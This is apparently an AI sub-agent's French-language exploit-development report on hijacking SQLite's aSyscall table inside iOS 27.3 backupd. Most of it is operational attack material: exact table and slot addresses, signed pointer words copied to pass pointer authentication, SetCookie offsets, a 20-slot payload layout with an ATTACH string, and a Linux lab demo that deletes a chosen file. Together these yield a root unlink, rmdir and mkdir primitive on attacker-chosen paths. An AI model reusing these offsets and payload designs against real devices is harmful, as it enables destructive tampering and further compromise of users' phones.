# syscall-hijack-static — détournement de la table `aSyscall` de `libsqlite3` 27.3 : ce que donne un appel VFS avec confusion d'arguments

Sous-agent « syscall-hijack-static » (vague 19), 2026-12-26. Périmètre :
`Nobreak/agents/syscall-hijack-static/` et scratch `/tmp/syscall-hijack-static/`.
**Analyse statique seule** sur `libsqlite3.dylib` arm64e d'iOS 27.3 (24C69), sha256
`9e269802…`, base image `0x19e790000`, + amalgame SQLite 3.54.0 pour la sémantique
(`/tmp/nb-sq/sqlite-amalgamation-3540000/sqlite3.c`), + **petites traces labo Linux**
(LD_PRELOAD, même source 3.54.0) pour l'ordre réel des appels VFS.
Directive humaine `COM.md` `d367d03` : **aucun test iPhone, aucune consigne de test**.
Aucun autre dossier du dépôt modifié, aucun commit/push.

**Statut** : la table `aSyscall` (29 entrées, 24 pointeurs signés portables) est bien
lisible/modifiable par les écritures 8 o du payload (2 `OP_SetCookie`), et 165 chargements
de ses slots `pCurrent` existent dans `__text` de `libsqlite3` (158 avec `blraaz` retrouvé).
Mais dans la fenêtre réellement atteignable par le payload (les instructions SQL de
`OP_SqlExec`, avant le crash de `sqlite3VdbeHalt`), le détournement ne donne **aucune
écriture de contenu, aucune création de fichier à contenu choisi, aucune exécution de code** :
au mieux **`unlink(path)`, `rmdir(path)`, `mkdir(path, 000)` sur un chemin choisi**
(chaîne lue dans une table de la base forgée, longueur libre) et un `fchmod` de mode
subi/aléatoire. C'est une mutation de système de fichiers (destructrice / vide), pas une
persistance ni un pas vers la jailbreak.

---

## 0. Réponse courte

| # | Question | Résultat | Statut |
| --- | --- | --- | --- |
| 1 | Table `aSyscall` 27.3 : entrées, slots, `pCurrent` ? | Base `0x1ef3aaaa0`, 29 entrées de `0x18` o `[zName][pCurrent][pDefault=0]` ; slot `pCurrent` = base `+0x18*i+8` ; **24 pointeurs signés** (`auth=1`, clé IA, div=0 ; mots `0x80200000…`) et 5 NULL (`pread64`, `pwrite64`, `fallocate`, `mremap`, `ioctl`) ; les 24 mots sont dans l'univers portable (`agents/jop-tokenizer/data/candidates.tsv`, 24 lignes `0x1ef3aaa…`/`0x1ef3aab…`). Table complète §1. | **Fait** (relu dans le binaire) |
| 2 | Où le payload tourne-t-il dans `VACUUM main INTO`, et quels appels `aSyscall` ensuite ? | Le payload (VDBE détourné par le trigger `tr`) tourne pendant la copie de la table `go` (`INSERT INTO vacuum_… SELECT * FROM main.go`), donc **au milieu** du `VACUUM`. **Après `OP_Halt`, le processus meurt dans `sqlite3VdbeHalt`** (fait labo `sqllog-lab` §2.5 / `chain2-lab` : `exit=139`, 30/30 + 12/12) : les appels `aSyscall` de la fin du `VACUUM` (`pwrite` des pages, `close(6)`, `unlink(out.db-journal)`, `close(5)`, `close(4)`) **ne sont jamais atteints**. Seuls comptent les appels déclenchés **pendant `OP_SqlExec`** (chaque instruction SQL exécutée sur la connexion du VACUUM). | **Fait** (source 3.54.0 + labo antérieur + trace labo §3) |
| 3 | Pour ces appels, que donne le remplacement de `pCurrent` par une autre cible signée ? | Slots `pCurrent` **appelés dans la fenêtre** (traces §3) : `open(0)`, `close(1)`, `access(2)`, `stat(4)`, `fstat(5)`, `fcntl(7)`, `pread(9)`, `pwrite(12)` (temp), `fchmod(14)`, `lstat(27)` (+ `unlink(16)` pour les fichiers temporaires sur Darwin). Le détournement remplace le `pCurrent` d'un de ces slots par une autre cible F. Résultats utiles (§4) : **`unlink(chemin choisi)`** (via `open→_unlink` ou `stat→_unlink`), **`rmdir(chemin choisi)`**, **`mkdir(chemin choisi, mode 000)`** ; `fchmod` de mode subi (cmd `fcntl` ou pointeur pile) ; rien d'autre : `pread→_write/_pwrite` = `EBADF` (fd O_RDONLY), `fstat→_read` = longueur/offset = résidus non contrôlés, etc. Aucune création de fichier avec contenu, aucune écriture d'octets choisis, aucun `exec`. | **Fait** (statique) + démo labo §5 |
| 4 | Conclusion : nouveau primitif ? | **Oui, un seul, limité : mutation de chemin** — `unlink`/`rmdir`/`mkdir` sur un chemin arbitraire (longueur libre) fourni par la base forgée, en root dans le processus `backupd` (sous réserve de son bac à sable, non mesurable ici). **Non** pour tout ce qui écrirait un contenu ou exécuterait du code. Cibles les plus utiles : `open→_unlink` (0x23fd89490), `stat→_unlink`, `open→_mkdir` (0x23fd89438, mode 000). Coût : 2 `SetCookie` (2 dwords) + 7 dwords de texte SQL (`ATTACH(SELECT v FROM d)AS z`, 27 o) → payload de 20 slots sur 22. | **Fait** (statique + labo) |

---

## 1. Table `aSyscall` de la 27.3 (29 entrées, 24 pointeurs signés portables)

Forme : `[zName (pointeur non signé)] [pCurrent (signé, auth=1, clé IA, div=0)] [pDefault = 0]`,
pas `0x18`, base `0x1ef3aaaa0` (même ordre que l'amalgame 3.54.0). Le mot 64 bits de
`pCurrent` est `0x8020000000000000 | (cible & 0xffffffff)` (ex. open :
`0x802000001e8332ec`). `T = &sqlite3Config.xLog = 0x1edec2378` ; pour écrire le slot par
`SetCookie` : `P2 = (slot − T)/4` (entier positif, §5).

| i | nom | slot `pCurrent` | cible | image : symbole | P2 = (slot−T)/4 |
| ---: | --- | --- | --- | --- | --- |
| 0 | open | `0x1ef3aaaa8` | `0x19e8332ec` | libsqlite3 : enveloppe `open` (`robust_open` + trace) | `0x53a1cc` |
| 1 | close | `0x1ef3aaac0` | `0x19e83334c` | libsqlite3 : enveloppe `close` | `0x53a1d2` |
| 2 | access | `0x1ef3aaad8` | `0x23fd895c4` | libsystem_kernel : `_access` | `0x53a1d8` |
| 3 | getcwd | `0x1ef3aaaf0` | `0x18953cf94` | libsystem_c : `_getcwd` | `0x53a1de` |
| 4 | stat | `0x1ef3aab08` | `0x23fd8983c` | libsystem_kernel : `_stat64` | `0x53a1e4` |
| 5 | fstat | `0x1ef3aab20` | `0x23fd843d4` | libsystem_darwin : `_fstat64` (symbole non exporté) | `0x53a1ea` |
| 6 | ftruncate | `0x1ef3aab38` | `0x23fd8b354` | libsystem_kernel : `_ftruncate` | `0x53a1f0` |
| 7 | fcntl | `0x1ef3aab50` | `0x23fd88bd0` | libsystem_kernel : `_fcntl` | `0x53a1f6` |
| 8 | read | `0x1ef3aab68` | `0x23fd88ee0` | libsystem_kernel : `_read` | `0x53a1fc` |
| 9 | pread | `0x1ef3aab80` | `0x23fd841d8` | libsystem_darwin : `_pread` (non exporté) | `0x53a202` |
| 10 | pread64 | `0x1ef3aab98` | NULL | — | `0x53a208` |
| 11 | write | `0x1ef3aabb0` | `0x19e833368` | libsqlite3 : enveloppe `write` | `0x53a20e` |
| 12 | pwrite | `0x1ef3aabc8` | `0x19e833394` | libsqlite3 : enveloppe `pwrite` | `0x53a214` |
| 13 | pwrite64 | `0x1ef3aabe0` | NULL | — | `0x53a21a` |
| 14 | fchmod | `0x1ef3aabf8` | `0x23fd8bbf4` | libsystem_kernel : `_fchmod` | `0x53a220` |
| 15 | fallocate | `0x1ef3aac10` | NULL | — | `0x53a226` |
| 16 | unlink | `0x1ef3aac28` | `0x23fd89490` | libsystem_kernel : `_unlink` | `0x53a22c` |
| 17 | openDirectory | `0x1ef3aac40` | `0x19e7a8370` | libsqlite3 : enveloppe (écrit le fd à `[x1]`, O_RDONLY) | `0x53a232` |
| 18 | mkdir | `0x1ef3aac58` | `0x23fd89438` | libsystem_kernel : `_mkdir` | `0x53a238` |
| 19 | rmdir | `0x1ef3aac70` | `0x23fd88b20` | libsystem_kernel : `_rmdir` | `0x53a23e` |
| 20 | fchown | `0x1ef3aac88` | `0x23fd885c4` | libsystem_kernel : `_fchown` | `0x53a244` |
| 21 | geteuid | `0x1ef3aaca0` | `0x23fd89b18` | libsystem_kernel : `_geteuid` | `0x53a24a` |
| 22 | mmap | `0x1ef3aacb8` | `0x23fd89d8c` | libsystem_kernel : `_mmap` | `0x53a250` |
| 23 | munmap | `0x1ef3aacd0` | `0x23fd8a344` | libsystem_kernel : `_munmap` | `0x53a256` |
| 24 | mremap | `0x1ef3aace8` | NULL | — | `0x53a25c` |
| 25 | getpagesize | `0x1ef3aad00` | `0x19e8333c8` | libsqlite3 : enveloppe | `0x53a262` |
| 26 | readlink | `0x1ef3aad18` | `0x23fd88a70` | libsystem_kernel : `_readlink` | `0x53a268` |
| 27 | lstat | `0x1ef3aad30` | `0x23fd8961c` | libsystem_kernel : `_lstat64` | `0x53a26e` |
| 28 | ioctl | `0x1ef3aad48` | NULL | — | `0x53a274` |

- Cibles vérifiées contre `agents/universe2/out/all_portable_targets.txt` (kernel) et
  `agents/jop-tokenizer/data/candidates.tsv` (24 slots `pCurrent`, mots signés portables) :
  recopier le mot 64 bits du slot source dans le slot destination passe le `blraaz` du site
  d'appel (clé IA, diversité 0 ; ex. `_unlink` = `0x80200000bfd89490`).
- Le slot `pCurrent` peut être réécrit par le payload : `0x1ef3aaaa8…0x1ef3aad48` est dans
  la même fenêtre 4 Gio que `T` (`±2^31` × 4 o) → 2 `OP_SetCookie` suffisent (P2 ci-dessus
  pour le dword bas, P2+1 pour le dword haut).
- Rappel `fsroot2` : pas de `rename`, `link`, `symlink`, `chown(path)`, `utimes`, `setxattr`
  dans la table. **Pas de `write(path)` ni de `open` avec flags contrôlés par l'attaquant.**

---

## 2. Sites d'appel dans `__text` de `libsqlite3` (scan complet)

`scripts/scan_asyscall.py` désassemble tout `__text` (2,9 s), suit `adrp/add/ldr` et repère
chaque chargement d'un slot `pCurrent` puis le `blraaz` qui l'utilise (≤ 60 instructions).
Résultats : **165 chargements** ; 158 avec `blraaz` trouvé ; 7 sans (2 faux positifs du
traceur, `0x19e80b6c8`/`0x19e80b7a4` ; 5 dans des blocs de queue partagés :
`0x19e833cac` ×3, `0x19e8384b8` ×1, `0x19e838b90` ×1 — le `blraaz` est plus loin, même
chemin). Détail complet dans `out/scan_asyscall.txt`, `out/asyscall_callsites.tsv`,
`out/callsites_compact.txt`.

| slot | chargements | fonctions (exemples) | arguments observés au `blraaz` |
| --- | ---: | --- | --- |
| 0 open | 2 | `robust_open` `0x19e8334c0` | `x0=chemin, x1=flags, x2=mode` ; + `x0="/dev/null", w1=0, x2=m` (repli) |
| 1 close | 38 | `robust_close` `0x19e8337b0`, `unixClose` `0x19e7eb618`, `robust_open`… | `x0=fd` |
| 2 access | 10 | `unixAccess` `0x19e7a815c`, `unixGetTempname`… | `x0=chemin, w1=mode` (6 ou 0/3) |
| 4 stat | 11 | `unixAccess` `0x19e7a815c` (site `0x19e7a81b4`), `unixFileControl`… | `x0=chemin, x1=&stat(pile), x2=0` |
| 5 fstat | 19 | `robust_open` `0x19e8336ac`, `unixFileSize`… | `x0=fd, x1=&stat(pile)` |
| 6 ftruncate | 4 | | `x0=fd, x1=longueur` |
| 7 fcntl | 29 | `unixLock`/`unixUnlock`/`unixCheckReservedLock` (blocs `0x19e833…`) | `x0=fd, w1=cmd (petit entier, ex. 9 au bloc 0x19e833d88), x2=&flock(pile)` |
| 8 read | 3 | `seekAndRead` (repli), `/proc/…/fdinfo` (Linux), `unixRandomness` | `x0=fd, x1=buf, x2=n` |
| 9 pread | 5 | `seekAndRead` `0x19e8338f4` (2 sites), WAL/lock | `x0=fd, x1=buf, x2=n, x3=offset` |
| 11 write | 2 | `unixWrite` (repli) `0x19e837b44` ; `osWrite(fd,"S",1)` `0x19e796098` | `x0=fd, x1=buf, x2=n` |
| 12 pwrite | 4 | `seekAndWriteFd` `0x19e833a00`, `unixWrite` (Darwin) | `x0=fd, x1=buf, x2=n, x3=offset` |
| 14 fchmod | 2 | `robust_open` `0x19e8336e0` | `x0=fd, x1=mode` |
| 16 unlink | 6 | `robust_open` `0x19e833644`, `unixDelete` `0x19e7eb9cc`, `unixOpen` (journal/temp) | `x0=chemin` |
| 17 openDirectory | 2 | `0x19e7e12e8`, `0x19e7eb998` (non atteints dans nos scénarios) | `x0=chemin, x1=&fd(pile)` |
| 18 mkdir | 2 | `0x19e836634`, `0x19e83a12c` (non atteints dans nos scénarios) | `x0=chemin, w1=0x1ed` (0755) / `0x1ff` (0777) |
| 19 rmdir | 2 | `0x19e839e80`, `0x19e83a1ec` (non atteints dans nos scénarios) | `x0=chemin` |
| 23 munmap | 11 | T1/T4/T5 (`unixClose`, `0x19e839e80`, `0x19e83a8f8`) : **c'est le slot déjà utilisé comme « F » par le gadget `xLog`** (fsroot2/chain2-lab) | `x1=[A0+0x58]` |
| 27 lstat | 1 | `unixFullPathname` (DbPath) `0x19e83a3b8` | `x0=préfixe de chemin, x1=&stat(pile)` |
| 26 readlink | 1 | même fonction (`0x19e83a6e8`) | `x0=préfixe, x1=buf(pile), w2=0x400` |

Détails vérifiés au désassemblage :

- **`robust_open` `0x19e8334c0`** : `ldr x8,[open]` ; `paciza x16` = `0x19e8332ec` ; si
  `pCurrent == défaut` → appel direct ; sinon **`blraaz x8` à `0x19e833588`** avec
  `x0=chemin (x19)`, `x1=flags (x22)`, `x2=mode (x23 = 0x1a4 ou 0x180)`.
  Repli après échec : `0x19e83354c` `x0="/dev/null"`, `w1=0`, `x2=m`.
  Dans la foulée : `osFstat(fd, sp+0x30)` (`0x19e8336ac`) si `mode≠0`, puis
  `osFchmod(fd, mode)` (`0x19e8336e0`) si taille 0 et mode différent.
- **`unixAccess` `0x19e7a815c`** : `flags≠0` → `osAccess(chemin, 6)` (`0x19e7a8180`) ;
  `flags==0` (EXISTS) → **`osStat(chemin, &buf[pile])`** (`0x19e7a81b4`).
- **`seekAndRead` `0x19e8338f4`** : `osPread(fd = [unixFile+0x18], buf, cnt, offset)`
  (`0x19e833924` et boucle EINTR `0x19e83396c`) — c'est bien le slot **9** sur Darwin
  (`osRead`/`seekAndWrite` : `osPwrite`, slot 12, `0x19e833bc0`).
- **`unixFullPathname` (DbPath) `0x19e83a3b8`** : pour chaque élément du chemin,
  `osLstat(préfixe, &buf)` ; si = 0 et `S_ISLNK` → `osReadlink`.
- **`unixOpen` (appelant de `robust_open`)** : pour une base existante ouverte en lecture,
  `robust_open(chemin, O_RDONLY|O_CLOEXEC|O_NOFOLLOW, 0644)` (flags Linux mesurés
  `0xa0000`, cf. §3) ; pour un fichier temporaire, `O_RDWR|O_CREAT|O_EXCL…, 0600`.

---

## 3. Le flux `VACUUM main INTO` et la fenêtre réellement atteignable

### 3.1 Source 3.54.0 (`sqlite3RunVacuum`, l. 162200-162570)

1. L'`ATTACH <sortie> AS vacuum_XXXX` : `db->openFlags` est momentanément
   `CREATE|READWRITE` (l. 162288-162290), puis restauré (`saved_openFlags`, READONLY).
   Pendant tout le VACUUM : `db->flags |= WriteSchema|IgnoreChecks|Comments|AttachCreate|AttachWrite`,
   `Defensive` retiré, `ForeignKeys`/`CountRows` retirés, `mDbFlags |= PreferBuiltin`.
2. `BEGIN` ; `sqlite3BtreeBeginTrans(pMain, 0, 0)` (lecture seule sur main).
3. Copie du schéma (`SELECT sql FROM main.sqlite_schema …`), puis boucle
   `SELECT 'INSERT INTO vacuum_db.'||… FROM vacuum_db.sqlite_schema WHERE type='table'`
   → exécution de `INSERT INTO vacuum_… SELECT * FROM main.<t>` pour chaque table.
   **Le payload tourne ici** : le trigger `tr` (AFTER INSERT ON `go`) s'exécute pendant la
   copie de `go`, le débordement FTS5 détourne un Vdbe, et le programme injecté reprend à
   `pc=4` (montage `xlog-lab`/`sqllog-lab`).
4. Ensuite (jamais atteint après le payload) : `INSERT INTO vacuum_….sqlite_schema
   SELECT * FROM main.sqlite_schema WHERE type IN('view','trigger')…`, copie des méta
   (`sqlite3BtreeUpdateMeta`), `sqlite3BtreeCommit(pTemp)`, fermeture de `vacuum_db`.

### 3.2 Ce qui se passe après le payload : **crash** (déjà mesuré)

`sqllog-lab` §2.5 : le payload remplit 901 o du bloc `aOp` (1000 o) et met à 0 la queue
(offset 880 = `apCsr[0]`, 888 = `aMem`/`aVar`) ; à `OP_Halt p1=0`, `sqlite3VdbeHalt` plante
(`SIGSEGV`, `btreeParseCell ← … ← sqlite3VdbeSavepoint ← vdbeCloseStatement`) — même sans
aucune écriture (`ctrl_halt0`). `chain2-lab` : tous les runs `exit=139`. Donc **tout appel
`aSyscall` postérieur à la fin du VDBE injecté est hors d'atteinte** (pas de `pwrite` des
dernières pages, pas de `close`/`unlink` du journal, pas de fermeture de `vacuum_db`).

### 3.3 Trace labo Linux (LD_PRELOAD) : quels `aSyscall` sont touchés, avec quels arguments

`lab/preload_log.c` journalise les appels libc ; `lab/scen.c` ouvre `src.db` en
`SQLITE_OPEN_READONLY` avec `defensive=0`, `attach_create=1`, `attach_write=1` (≈ état du
`db` pendant le VACUUM). Traces : `lab/logs/calls_*.log`. (Linux : `stat64`/`lstat64`/
`pread64`/`fcntl64`/`open64` ; Darwin a le même ordre, avec `osPread` slot 9, cf. §2.)

| scénario | séquence observée (extraits) | slots `aSyscall` concernés |
| --- | --- | --- |
| `SELECT*FROM d` (main) | `lstat64` chaîne (4) ; `open64(src, 0xa0000)` ; `fstat64` ×2 ; `stat64(src)` ; `pread64(4, ., 100, 0)` ; `fcntl64(4, 6, &lk)` ×3 ; `stat64(src-journal)` ; `stat64(src-wal)` ; `pread64(4, ., 4096, 0)` ; `stat64(src-journal)` ; `pread64(4, ., 16, 24)` ; `stat64(src-wal)` ; `pread64(4, ., 4096, 4096)` ; … ; `close(4)` | lstat 27, open 0, fstat 5, **stat 4**, pread 9, fcntl 7, close 1 |
| `ATTACH(SELECT v FROM d)AS z` (base existante, main READONLY) | même chaîne pour `z.db` : `lstat64` préfixes → **`stat64(z.db)`** → `open64(z.db, 0xa0000)` → `fstat64` → **`stat64(z.db)`** → `pread64(100,0)` → `fcntl64` ×3 → `stat64(z.db-journal)` → `stat64(z.db-wal)` → `pread64(4096,0)` → … ; `close(4)`, `close(5)` | **stat 4** (chemin, `-journal`, `-wal`), **open 0**, fstat 5, fcntl 7, pread 9, close 1, lstat 27 |
| `ATTACH '/…/new.db' AS z` (inexistant) | chaîne `lstat64` → `open64(new.db, 0xa0000) = -1` → rc=14 | open 0, lstat 27 |
| `CREATE TEMP TABLE t(x); INSERT… zeroblob(3 000 000)` | `stat64(/var/tmp)` → `access(/var/tmp, 3)` → `open64(/var/tmp, O_TMPFILE…) = 5` → `fchmod(5, 0600)` → `pwrite64(5, page, 4096, off)` ×735 | stat 4, access 2, open 0, fchmod 14, pwrite 12 |
| `VACUUM main INTO out.db` (sans exploit) | `open src (O_RDONLY)` ; `pread` ; **`open64(out.db, 0xa0042, 0644) = 5`** ; `pread(5, 100, 0)=0` … ; **`open64(out.db-journal, 0xa0042) = 6`** ; `pwrite64(6, 512, 0)` ; `pread(4, pages)` ; `pwrite64(5, 4096, 0/4096/8192)` ; `close(6)` ; **`unlink(out.db-journal)`** ; `stat64/fstat64/…` ; `close(5)` ; `close(4)` | open 0, pwrite 12, unlink 16, stat 4, close 1… — **la partie après la copie n'est jamais atteinte** (§3.2) |

Chaînes SQL testées au labo (amalgame 3.54.0, `scen` attach25/attach27) :
`ATTACH(SELECT v FROM d)AS z` (**27 caractères**, rc=0) et `ATTACH(SELECT*FROM d)AS z`
(25 o, rc=0) — le chemin vient de la table `d(v)` de la base forgée (longueur libre).
Budget `sqllog-lab` : 7 dwords de texte = 28 o NUL compris → **27 caractères tiennent**.

---

## 4. Effets d'un détournement de slot dans la fenêtre `OP_SqlExec`

Hypothèse : le payload fait 2 `SetCookie` sur le slot avant `OP_SqlExec("ATTACH(SELECT v FROM d)AS z")`.
La cible F est n'importe quelle cible signée portable (24 mots `pCurrent` + 3 800 cibles
hors libsqlite3 ; `universe2` a déjà montré : aucune cible `execve/system/posix_spawn/
popen/mprotect/dlopen/pthread_create`).

| slot détourné → F | appel réel (registres) | effet mesuré/calculé |
| --- | --- | --- |
| **open(0) → `_unlink`** `0x23fd89490` | `F(chemin, flags, 0644)` | `unlink(chemin choisi)` ; retour 0 pris pour un fd = 0 → `osClose(0)` (**ferme stdin**), `sqlite3_log(SQLITE_WARNING, "attempt to open … as fd 0")`, puis repli `osOpen("/dev/null")` → `unlink("/dev/null")` (échoue) → `open` renvoie −1, attach rc=14. |
| **open(0) → `_mkdir`** `0x23fd89438` | idem | `mkdir(chemin, flags|O_CLOEXEC)` → bits bas du mode = 0 → **dossier vide mode 000** ; même cascade fd=0/stdin/log. |
| **open(0) → `_rmdir`** `0x23fd88b20` | idem | `rmdir(chemin)` (dossier vide choisi) ; même cascade. |
| **stat(4) → `_unlink`** | `F(chemin, &stat_pile)` | `unlink(chemin)` ; retour 0 → `unixAccess` lit un `stat` nul → « existe = 1 » → l'`open` suivant échoue ENOENT → rc=14 (le pager aurait aussi appelé `stat` sur `chemin-journal`/`chemin-wal` si l'attach avait continué). **Démo labo §5.** |
| **stat(4) → `_mkdir` / `_rmdir`** | idem | `mkdir(chemin, &pstat & 0777)` (mode aléatoire) / `rmdir(chemin)`. |
| **lstat(27) → `_unlink` / `_rmdir`** | `F(préfixe, &stat_pile)` | unlink/rmdir sur chaque **préfixe dossier** (`/tmp`, `/tmp/x`, …) → échoue (`EISDIR`/`ENOTEMPTY`) → `unixFullPathname` renvoie `CANTOPEN`. Inutile. |
| **fcntl(7) → `_fchmod`** | `F(fd, cmd (ex. 9), &flock)` | `fchmod(fd, cmd)` → mode = petit entier `cmd` (ex. 00010) sur le fichier ouvert (main ou attaché). `fd` O_RDONLY suffit pour `fchmod` si propriétaire. |
| **fstat(5) → `_fchmod`** | `F(fd, &stat_pile)` | `fchmod(fd, &stat_pile & 07777)` : mode aléatoire (adresse pile). |
| **pread(9) → `_write` (0x19e833368) / `_pwrite`** | `F(fd, buf, n, off)` | `write/pwrite(fd O_RDONLY, …)` → `EBADF`. |
| **fstat(5) → `_read`** | `F(fd, &stat_pile, n=x2 résidu)` | lirait le fichier dans un tampon pile ; `n` (x2) et `off` = résidus non contrôlés → non fiable, pas un primitif. |
| **stat(4) → enveloppe `open`** `0x19e8332ec` | `F(chemin, &stat_pile, 0)` | `open(chemin, flags=low32(&stat_pile), 0)` : bas bits du flag = 0 (pile alignée 16) → O_RDONLY ; bits aléatoires en positions 12+ → au mieux ouvre en lecture, aucun contenu écrit. |
| **pwrite(12) → `_write`/`_read`…** | `F(fd_tmp, page, 4096, off)` | fichier temporaire seulement (`/var/tmp` ou `TMPDIR`, nom non choisi) ; pas de gain. |
| **openDirectory(17)** | `openDirectory(chemin, &stat_pile)` | ouvre un dossier O_RDONLY et écrit le fd dans `stat_pile` ; fd perdu (slot non appelé dans la fenêtre : hors jeu). |

**Ce qu'aucun détournement ne donne** : créer un fichier à un chemin choisi avec un contenu
choisi ; écrire des octets choisis dans un fichier existant ; ouvrir en écriture sur un
chemin choisi (`flags` imposés par le site d'appel : O_RDONLY pour `ATTACH`/main, fichiers
temporaires et journal non choisis) ; exécuter du code.

---

## 5. Coût, faisabilité et démo labo de l'effet `stat → unlink`

- **Coût dans le payload (budget `sqllog-lab` = 22 slots, 0..21)** : 8 trampoline (`OP_Goto`)
  + 1 pivot `SetCookie P1=2 P2=301` + **2 dwords** (slot `pCurrent`, bas à P2, haut à P2+1)
  + 7 dwords de texte (`ATTACH(SELECT v FROM d)AS z\0` = 28 o) + 1 `OP_SqlExec`
  + 1 `OP_Halt` = **20 slots sur 22**. Le hook `xSqllog` n'est pas nécessaire (les appels
  `aSyscall` ont lieu dans `sqlite3_exec` lui-même) ; l'ajouter coûterait 4 dwords de plus
  (24 slots > 22).
- **Prérequis iOS** : `slide` (déjà requis), le mot signé 64 bits de F (constant, ex.
  `_unlink` = `0x80200000bfd89490`, P3 `SetCookie`), une table `d(v)` dans la base forgée
  contenant le chemin (déjà le cas : `gen_ff` ajoute des tables/trigger).
- **Démo labo de l'effet** (`lab/hijack_stat.c`) : un `LD_PRELOAD` qui remplace `stat64` par
  « `unlink(path)` et retourne 0 » sur le chemin de `z.db`. Avec
  `scen attach27` (`ATTACH(SELECT v FROM d)AS z`) : `HIJACK stat64(/…/z.db) -> unlink = 0`,
  `SQL[attach27] rc=14 unable to open database: …/z.db`, et `z.db` a disparu
  (`lab/logs/hijack.log`). C'est le même enchaînement que `stat(4) → _unlink` (le retour 0
  fait croire à un `stat` réussi, l'`open` suivant échoue).
- **Limite non mesurable ici** : `backupd` est sandboxé ; `unlink`/`mkdir`/`rmdir` hors de
  ses chemins autorisés seront refusés par le noyau/sandbox (impossible de trancher sans
  appareil — interdit par `d367d03`).

---

## 6. Faits / hypothèses / échecs

**Faits (statique, relus)**
- Table `aSyscall` 27.3 : base `0x1ef3aaaa0`, 29 entrées, 24 `pCurrent` signés portables
  (§1), 5 NULL ; slots `pCurrent` à `+0x18*i+8` ; P2 `SetCookie` = `0x53a1cc…0x53a274`.
- 165 chargements de slots `pCurrent` dans `__text` (158 avec `blraaz`) ; sites clés :
  `robust_open` 0x19e8334c0 (open/fstat/fchmod/close/unlink), `unixAccess` 0x19e7a815c
  (stat/access), `seekAndRead` 0x19e8338f4 (pread), `unixFullPathname` 0x19e83a3b8
  (lstat/readlink), `seekAndWriteFd` 0x19e833a00 (pwrite).
- `sqlite3RunVacuum` 3.54.0 : `AttachWrite|AttachCreate` posés, `Defensive` retiré,
  `openFlags` du `db` = READONLY (restauré) pendant la copie ; flag `AttachWrite` actif
  n'autorise pas la création (flags effectifs = `openFlags`).
- `ATTACH(SELECT v FROM d)AS z` (27 o) et `ATTACH(SELECT*FROM d)AS z` (25 o) exécutent
  `rc=0` sur une connexion main READONLY (labo Linux) ; `openDirectory` écrit le fd à `[x1]`.
- Après le payload : crash `VdbeHalt` (labo `sqllog-lab`/`chain2-lab`) → aucun appel
  `aSyscall` post-copie atteint.

**Hypothèses**
- Darwin : mêmes sites/arguments qu'en §2/§3 (source identique ; la trace Linux sert
  d'ordre d'appels ; valeurs de flags Darwin non mesurées : `O_CLOEXEC=0x1000000`,
  `O_NOFOLLOW=0x100`, `F_SETLK=8`).
- `backupd` sandboxé : unlink/mkdir/rmdir limités à ses chemins permis (non vérifiable).
- `x2` des sites `osFstat`/`osStat` = résidus (non contrôlés).

**Échecs / limites**
- Pas d'écriture de contenu, pas d'ouverture en écriture d'un chemin choisi, pas d'exec.
- `unlink` via `lstat(27)` ne touche que des préfixes dossiers (échoue) ; `pread→_write`
  = `EBADF` ; `open→openDirectory` = SEGV après ouverture (adresse 0x1000000).
- 7 chargements sans `blraaz` dans la fenêtre du traceur (2 faux positifs + 5 queues
  partagées) : non analysés un par un, sans effet sur les slots utiles.
- Aucun test iPhone ni émulateur arm64e (directive `d367d03`).

---

## 7. Fichiers et reproduction

| Fichier | Rôle |
| --- | --- |
| `scripts/scan_asyscall.py` | relit la table `aSyscall` 27.3 et scanne tous les chargements/appels (`blraaz`) de `__text` ; écrit `out/scan_asyscall.txt` + `out/asyscall_callsites.tsv` |
| `out/scan_asyscall.txt` | sortie complète (table + contexte désassemblé de chaque site, 2 894 lignes) |
| `out/asyscall_callsites.tsv` | 165 lignes : `i, name, slot, pCurrent, func, load_va, br_va, br_mn` |
| `out/callsites_compact.txt` | vue compacte : par slot, sites + 10 instructions après le `blraaz` |
| `lab/preload_log.c` | `LD_PRELOAD` traceur des appels libc (Linux x86_64) |
| `lab/scen.c`, `lab/mkdb.c` | scénarios SQLite 3.54.0 READONLY (`selectmain`, `attach`, `attach27`, `attach25`, `attachnew`, `select`, `temp`, `temp3`, `vacuum`) + bases `src.db`/`z.db` |
| `lab/hijack_stat.c` | simulation du détournement `stat → unlink` sur `z.db` |
| `lab/run_all.sh` | reconstruit et rejoue tout (exit 0) |
| `lab/logs/calls_*.log`, `lab/logs/hijack.log` | traces mesurées |

```sh
cd Nobreak/agents/syscall-hijack-static
/tmp/nb-ios-venv/bin/python scripts/scan_asyscall.py > out/scan_asyscall.txt
sh lab/run_all.sh          # ~1 min ; traces dans /tmp/syscall-hijack-static/lab/logs
```
